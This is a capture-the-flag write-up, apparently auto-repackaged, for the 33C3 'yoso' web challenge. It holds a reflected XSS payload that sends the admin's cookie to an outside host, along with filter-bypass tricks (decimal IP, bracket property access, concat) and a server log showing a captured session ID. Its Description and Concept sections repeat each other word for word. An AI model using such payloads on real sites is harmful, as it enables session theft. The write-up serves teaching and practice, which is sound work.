# web 250 yoso

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-94E7432EB4F54ADF`
> Repository: p4-team/ctf
> Original path: 2016-12-27-33c3/web_250_yoso/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-12-27-33c3/web_250_yoso/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 2016 12 27 33 C 3
**Difficulty:** 

## Description

yoso(web, 250, 38 solves) You only live once, so why search twice? (admins love to search for flags btw) We are able to send a link to admin, which he then visits. Our goal is to download admin's bookmarks. After some investigation, we found a reflected xss at http://{target_ip}:1337/download.php?zip=alert("hello world") So all we have to do now is either steal the admins'c cookie or get the zip with a ajax/xmlhttp request and then send a request to ourdomain.com/+data. We'll go with the first option, as it's a lot easier. Payload: window.location = "http://nazywam.host/itWorks!"+document.cookie window["location"] = "http://1558071511/itWorks!""concat" This allows us to get the cookie And finally, the flag: 33C3_lol_wHo_needs_scr1pts_anyway

## Concept

yoso(web, 250, 38 solves) You only live once, so why search twice? (admins love to search for flags btw) We are able to send a link to admin, which he then visits. Our goal is to download admin's bookmarks. After some investigation, we found a reflected xss at http://{target_ip}:1337/download.php?zip=alert("hello world") So all we have to do now is either steal the admins'c cookie or get the zip with a ajax/xmlhttp request and then send a request to ourdomain.com/+data. We'll go with the first option, as it's a lot easier. Payload: window.location = "http://nazywam.host/itWorks!"+document.cookie window["location"] = "http://1558071511/itWorks!""concat" This allows us to get the cookie And finally, the flag: 33C3_lol_wHo_needs_scr1pts_anyway

## Objective

Reproduce the documented solution for web 250 yoso and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
Unfortunately, the zip parameter is filtered, all dots are removed. So we have to find a way to bypass it.

 * `nazywam.host` can be easily changed into a decimal ip, `1558071511`
 * `window.location` and `document.cookie` can be written as `window["location"]` and `document["cookie"]`
 * `string + string` -> `string["concat"](string)`

Final payload:

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
{target_ip} - - [29/Dec/2016:11:46:48 +0100] "GET /itWorks!PHPSESSID=ol8gur9chbfq0g0ufnm6h8vrc1 HTTP/1.1" 404 143 "http://{target_ip}:1337/download.php?zip=%3Cscript%3Ewindow[%22location%22]%20=%20%22http://1558071511/itWorks!%22[%22concat%22](document[%22cookie%22])%20%3C/script%3E" "Mozilla/5.0 (Unknown; Linux x86_64) AppleWebKit/538.1 (KHTML, like Gecko) PhantomJS/2.1.1 Safari/538.1"

## Source

- Repository: `p4-team/ctf`
- Path: `2016-12-27-33c3/web_250_yoso/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-12-27-33c3/web_250_yoso/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
